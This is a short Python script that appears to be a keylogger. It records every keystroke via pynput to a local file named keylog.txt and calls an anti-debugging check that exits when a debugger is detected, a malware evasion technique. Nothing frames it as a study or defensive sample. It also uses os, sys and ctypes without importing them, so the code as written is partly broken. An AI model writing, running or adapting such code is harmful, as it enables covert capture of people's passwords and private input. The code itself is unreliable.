import pynput
from pynput.keyboard import Key, Listener

def is_debugger_attached():
    # Check if a debugger is attached
    try:
        pid = os.getpid()
        phandle = ctypes.windll.kernel32.OpenProcess(ctypes.c_uint(0x400 | 0x10 | 0x1F0FFF), 0, pid)
        if ctypes.windll.kernel32.CheckRemoteDebuggerPresent(phandle, ctypes.byref(ctypes.c_int())):
            print("[!] Debugger detected. Terminating.")
            sys.exit(0)
    except Exception as e:
        print(f"Error: {e}")

def on_press(key):
    # Convert the key to string format
    key_str = str(key)

    # Remove quotes from the string
    key_str = key_str.replace("'", "")

    # Replace special keys with their names
    if key == Key.space:
        key_str = "space"
    elif key == Key.enter:
        key_str = "enter\n"
    elif key == Key.backspace:
        key_str = "backspace"
    elif key == Key.shift_l or key == Key.shift_r:
        key_str = "shift"
    elif key == Key.ctrl_l or key == Key.ctrl_r:
        key_str = "ctrl"
    elif key == Key.alt_l or key == Key.alt_r:
        key_str = "alt"

    # Write the key press to the log file
    with open("keylog.txt", "a") as f:
        f.write(key_str)

def on_release(key):
    # Exit the script when the 'esc' key is pressed
    if key == Key.esc:
        return False

# Check if a debugger is attached
is_debugger_attached()

with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
